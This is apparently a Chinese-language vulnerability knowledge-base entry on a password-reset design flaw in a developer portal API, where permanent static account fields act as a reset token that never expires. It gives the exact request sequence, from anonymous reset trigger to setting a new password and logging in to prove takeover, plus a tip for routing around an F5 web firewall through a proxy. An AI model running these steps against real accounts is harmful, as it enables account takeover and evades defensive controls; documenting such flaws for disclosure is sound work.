# 找回口令令牌 = 账号永久静态字段：不轮换、不过期、无一次性语义

## 适用面
SPA + Node/Mongo 风格 API 的门户，找回口令链路：
匿名 `POST /autenticacoes/senhas {cpf}` 触发发信 → 邮件里给重置链接 → `PUT /autenticacoes/senhas` 设密。
重置链接把账号的两个**永久静态字段**直接当 bearer token 放在 URL 里：

    .../cadastro-senha?hash=<hashCadastroSenha>&parceiro=<账号 _id>&recuperacao=true

## 前置
- 一个**自己控制的**门户账号（用于观察自己的找回邮件流；不要对他人账号触发）。
- 可控收件箱（自建域/临时邮箱）读取原始邮件。
- 目标 API 可达；直连被前置 F5 ASM 500 拒时改走平台代理出口。

## 步骤
    # 1) 匿名触发找回（只需 CPF）
    POST https://<api>/portal-developers/v2/autenticacoes/senhas
    client_id: <前端 bundle 里的固定 client_id>
    Content-Type: application/json
    {"cpf":"<自己的CPF>"}
    → 200 {"mensagem":"A recuperação de senha foi realizada com sucesso."}

    # 2) 解析邮件原文，取重置链接
    → https://<portal>/cadastro-senha?hash=<hashCadastroSenha>&parceiro=<_id>&recuperacao=true

    # 3) 隔 30–60 分钟再触发一次，对比两封邮件
    → hash 与 parceiro 逐字节相同 = token 不轮换、不过期、不是一次性 opaque token

    # 4) 用该链接的参数直接设密
    PUT https://<api>/portal-developers/v2/autenticacoes/senhas
    client_id: <同上>
    {"id":"<_id>","hashCadastroSenha":"<hash>","email":"<注册邮箱>","cpf":"<CPF>","senha":"<新口令>"}
    → 200 {"mensagem":"O cadastro da senha foi realizado com sucesso."}
    # 随后 POST /autenticacoes/logins 用新口令 → 200 返回 JWT（证明接管成功）

## 判据（gate 矩阵）
| 变体 | 期望 |
|---|---|
| id + hash + email + cpf 四项精确匹配 | 200，设密成功并可登录 |
| email 错 | 400 |
| 缺 email / cpf | 400 |
| cpf 错 | 400 |
| 账号已设密（isSenhaCadastrada=true） | 400（本类实现常以「是否已设密」为状态门） |

关键结论不是「四项要匹配」，而是：**匹配项来自永久静态字段，且跨多次找回完全不变**。

## 影响
任何获得过一次找回邮件的人（邮箱被接管/自动转发/邮件日志留存/截图外泄）
都可凭这组**永久有效**参数反复重置口令，无需再接触邮箱。
不是「一次性邮件链接泄露」，而是「账号静态字段即令牌」的设计缺陷。

## 与同族条目的关系
同一端点的「设密接口不校验调用者身份」问题另见 kb
`sicoob-portal-developers-autenticacoes-senhas-zero-auth-pass`；
本条补的是 token 生命周期（静态、不轮换、不过期）这一独立缺陷，二者叠加后攻击面更大。

## 失败原因
1. 未先触发找回 → 服务端以「未进入找回态」拒绝（400）。
2. hash/parceiro 抄错一位、URL 编码破坏 → 400。
3. 账号已设密 → 400；用自己新建的未设密账号复现。
4. 直连被 F5 ASM 500 拒 → 改走代理出口；或请求缺 client_id 头 → 401/400。
5. 邮件投递延迟/进垃圾箱 → 等 1–2 分钟，检查垃圾箱。